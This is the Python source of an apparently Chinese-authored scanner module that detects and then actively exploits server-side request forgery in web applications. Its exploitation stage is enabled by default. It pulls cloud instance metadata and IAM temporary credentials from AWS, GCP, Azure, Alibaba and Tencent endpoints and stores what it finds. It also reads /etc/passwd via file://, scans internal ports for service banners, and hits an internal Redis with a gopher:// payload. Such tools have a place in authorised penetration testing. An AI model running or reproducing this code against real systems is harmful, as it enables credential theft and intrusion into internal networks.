"""
SSRF（服务端请求伪造）检测 + 利用模块（主动）
Author: 火柴 | GitHub: huocai250

阶段 1（检测）：向「URL 汇聚参数」注入 canary，靠连接错误特征/回显判断。
阶段 2（利用，config.exploit=True 默认开启）：
  - 云元数据读取：AWS / GCP / Azure / 阿里云 / 腾讯云（含 IAM 临时凭据端点）；
  - 内网探测：127.0.0.1 / localhost 常用端口（22/80/3306/6379/9200/11211…）；
  - 伪协议：file:// 读本地文件、gopher:// 打 Redis（无回显时看 banner）。
每条结果都会附「读到的内容片段」，能直接确认是否真正打通。
"""
import re
from core.scanner import BaseScanner
from core.colors import log
from core.version import canary_usable
from utils.http import build_url

SSRF_PARAM_NAMES = {
    "url", "uri", "link", "src", "source", "dest", "redirect", "redirect_uri",
    "image", "img", "load", "fetch", "site", "domain", "callback", "webhook",
    "feed", "host", "proxy", "target", "u", "path", "file", "page", "open",
    "next", "data", "reference", "ref", "continue", "return", "returnurl",
}

CONNECT_SIGNS = [
    r"Connection refused", r"Failed to connect", r"Name or service not known",
    r"getaddrinfo", r"couldn'?t connect to host", r"cURL error \d+",
    r"UnknownHostException", r"No route to host", r"Connection timed out",
    r"nodename nor servname", r"Could not resolve host", r"HTTPConnectionPool",
    r"ECONNREFUSED", r"EHOSTUNREACH", r"upstream connect error",
]

# 云元数据端点（命中签名即说明能读到实例凭据/信息）
METADATA_TARGETS = [
    ("AWS 实例元数据", "http://169.254.169.254/latest/meta-data/",
     [r"ami-id", r"instance-id", r"placement/", r"security-credentials"]),
    ("AWS IAM 临时凭据", "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
     [r"AccessKeyId", r"SecretAccessKey", r"Token"]),
    ("GCP 元数据", "http://metadata.google.internal/computeMetadata/v1/instance/",
     [r"attributes/", r"service-accounts", r"hostname", r"zone"]),
    ("Azure 元数据", "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
     [r"\"compute\"", r"vmId", r"subscriptionId"]),
    ("阿里云元数据", "http://100.100.100.200/latest/meta-data/",
     [r"instance-id", r"region-id", r"owner-account-id"]),
    ("腾讯云元数据", "http://metadata.tencentyun.com/latest/meta-data/",
     [r"instance-id", r"region", r"local-ipv4"]),
    ("file 协议读文件", "file:///etc/passwd", [r"root:.*:0:0:"]),
    ("file 协议读 hosts", "file:///etc/hosts", [r"localhost", r"127\.0\.0\.1"]),
]

# 内网探测：主机 × 端口（只做 TCP 连通性 + 少量协议 banner 判定）
INTERNAL_HOSTS = ["127.0.0.1", "localhost", "169.254.169.254"]
INTERNAL_PORTS = [22, 80, 443, 3306, 5432, 6379, 9200, 11211, 8080, 8500]

PORT_BANNERS = {
    6379: [r"-ERR", r"redis_version", r"\*1\r\n"],
    9200: [r"You Know, for Search", r"cluster_name"],
    3306: [r"mysql_native_password", r"MariaDB"],
    11211: [r"STAT ", r"VERSION "],
    8500: [r"Consul", r"\"Member\""],
}

REDIS_GOPHER = ("gopher://127.0.0.1:6379/_INFO%0d%0aQUIT%0d%0a")


def _looks_url(val):
    if not val:
        return False
    v = str(val).lower()
    return (v.startswith(("http://", "https://", "//", "ftp://"))
            or bool(re.match(r'^[a-z0-9.\-]+\.[a-z]{2,}(/|$)', v)))


class SSRFScanner(BaseScanner):
    name = "ssrf"
    passive = False

    def run(self):
        canary = getattr(self.config, "canary", "")
        exploit = getattr(self.config, "exploit", True)
        log("INFO", f"SSRF 检测（canary={canary}；利用级={'开' if exploit else '关'}）...")
        targets = self._targets()
        if not targets:
            log("INFO", "  未发现疑似 URL 参数")
            return
        self.map(self._test, targets)

    def _targets(self):
        out, seen = [], set()
        for ip in self.ctx.injection_points:
            for pname, pval in ip["params"].items():
                if pname.lower() in SSRF_PARAM_NAMES or _looks_url(pval):
                    key = (ip["url"], ip["method"], pname)
                    if key not in seen:
                        seen.add(key)
                        out.append((ip["url"], ip["method"], dict(ip["params"]), pname))
        if not out:
            for pname in ("url", "uri", "target", "redirect", "image", "fetch"):
                out.append((self.target, "GET", {pname: "http://example.com"}, pname))
        return out

    # ---------- 请求封装 ----------

    def _send(self, url, method, params, pname, probe, headers=None):
        test = dict(params)
        test[pname] = probe
        if method == "POST":
            return self.post(url, data=test, headers=headers)
        return self.get(build_url(url, test), headers=headers)

    # ---------- 主流程 ----------

    def _test(self, target):
        url, method, params, pname = target
        canary = getattr(self.config, "canary", "")
        exploit = getattr(self.config, "exploit", True)
        confirmed = False
        # OOB 信标优先：每参数点唯一 token，回连可归属
        oob = getattr(self.ctx, "oob", None)
        oob_ok = oob is not None and oob.usable()
        token = oob.register(f"ssrf:{pname}", url) if oob_ok else ""

        # 1) canary 检测（需要真实可控域）
        if oob_ok or canary_usable(canary):
            probes = ([oob.callback_url(token)] if oob_ok else
                      [f"http://{canary}/wvsssrf",
                       f"https://{canary}/wvsssrf"])
            for probe in probes:
                r = self._send(url, method, params, pname, probe)
                if r is None:
                    continue
                body = r.text or ""
                for sign in CONNECT_SIGNS:
                    if re.search(sign, body, re.I):
                        self.add("SSRF", "HIGH",
                                 f"参数 '{pname}' 存在 SSRF（服务端尝试请求外部地址并返回连接错误）",
                                 evidence=f"probe={probe} 触发 '{sign}' @ {url}",
                                 url=url, confidence="疑似",
                                 tag=f"ssrf:{pname}@{url}")
                        confirmed = True
                        break
                if probe.split("/")[2] in body:
                    self.add("SSRF", "MEDIUM",
                             f"URL 参数 '{pname}' 回显注入地址；请在 collaborator 确认是否真实发起请求",
                             evidence=f"probe={probe} @ {url}", url=url,
                             confidence="信息", tag=f"ssrf:{pname}@{url}")
                    confirmed = True
                if confirmed:
                    break
        else:
            # 占位域无法回连：仍用「连接错误特征」做启发式判断
            r = self._send(url, method, params, pname, "http://127.0.0.1:1/wvsssrf")
            if r is not None and any(re.search(s, r.text or "", re.I) for s in CONNECT_SIGNS):
                self.add("SSRF", "MEDIUM",
                         f"参数 '{pname}' 疑似 SSRF（请求 127.0.0.1:1 返回连接错误特征）",
                         evidence=f"probe=http://127.0.0.1:1/wvsssrf @ {url}",
                         url=url, confidence="疑似", tag=f"ssrf:{pname}@{url}")
                confirmed = True

        if oob_ok and oob.hits(token=token):
            self.add("SSRF", "CRITICAL",
                     f"URL 参数 '{pname}' 触发 OOB 回连，SSRF 确认",
                     evidence=f"token={token} @ {url}", url=url,
                     confidence="确认", tag=f"ssrf-oob:{pname}@{url}")
            confirmed = True

        if not exploit:
            return url if confirmed else None

        # 2) 云元数据读取
        for label, probe, signs in METADATA_TARGETS:
            r = self._send(url, method, params, pname, probe)
            body = (r.text or "") if r is not None else ""
            if not body:
                continue
            for sign in signs:
                if re.search(sign, body, re.I):
                    snippet = self._snippet(body, sign)
                    log("VULN", f"[SSRF-元数据] {label} @ {url} ({pname})")
                    self.add("SSRF", "CRITICAL",
                             f"SSRF 读取成功: {label}",
                             evidence=f"{probe}\n{snippet}",
                             url=url, confidence="确认",
                             tag=f"ssrf-meta:{pname}@{url}")
                    self.ctx.store.add_token(url, f"ssrf:{label}",
                                             snippet[:120], note=pname)
                    self.ctx.store.add_file(url, label, snippet[:400])
                    confirmed = True
                    break

        # 3) 内网探测（端口连通性 + banner）
        opened = self._scan_internal(url, method, params, pname)
        if opened:
            log("VULN", f"[SSRF-内网] {len(opened)} 个内部端口可经 SSRF 访问")
            self.add("SSRF", "HIGH",
                     f"参数 '{pname}' 可用于内网探测，开放端口: "
                     + ", ".join(opened[:12]),
                     evidence=f"target={url} param={pname}",
                     url=url, confidence="确认",
                     tag=f"ssrf-int:{pname}@{url}")

        # 4) gopher 打 Redis
        r = self._send(url, method, params, pname, REDIS_GOPHER)
        if r is not None and re.search(r"redis_version|connected_clients", r.text or "", re.I):
            self.add("SSRF", "CRITICAL",
                     f"参数 '{pname}' 支持 gopher://，可经 SSRF 直接操作内网 Redis",
                     evidence=f"{REDIS_GOPHER}\n{self._snippet(r.text, 'redis_version')}",
                     url=url, confidence="确认",
                     tag=f"ssrf-gopher:{pname}@{url}")
            confirmed = True

        return url if confirmed else None

    def _scan_internal(self, url, method, params, pname):
        """内网端口探测：只认「目标自己带回来的 banner」。

        不能用扫描器本机到 127.0.0.1 的连通性当证据（那是扫描器自己的网络）。
        先用必然关闭的端口做基线，再要求候选端口的响应里出现基线中不存在的
        协议 banner 特征，才算目标侧 SSRF 成功。
        """
        opened = []
        base = self._send(url, method, params, pname, "http://127.0.0.1:9/")
        base_body = (base.text or "") if base is not None else ""
        for host in INTERNAL_HOSTS:
            for port in INTERNAL_PORTS:
                probe = f"http://{host}:{port}/"
                r = self._send(url, method, params, pname, probe)
                body = (r.text or "") if r is not None else ""
                if not body or body == base_body:
                    continue
                if any(re.search(s, body, re.I) for s in CONNECT_SIGNS):
                    continue
                signs = PORT_BANNERS.get(port, [])
                hits = [s for s in signs
                        if re.search(s, body, re.I)
                        and not (base_body and re.search(s, base_body, re.I))]
                if not hits:
                    continue
                opened.append(f"{host}:{port}")
                self.add("SSRF", "HIGH",
                         f"SSRF 内网服务可达: {host}:{port}（目标回显协议 banner）",
                         evidence=f"{probe}\n{self._snippet(body, hits[0])}",
                         url=url, confidence="确认",
                         tag=f"ssrf-svc:{host}:{port}")
        return opened

    @staticmethod
    def _snippet(body, sign=""):
        body = body or ""
        if sign:
            m = re.search(sign, body, re.I)
            if m:
                start = max(0, m.start() - 80)
                return body[start:m.end() + 200].strip()
        return body[:300].strip()
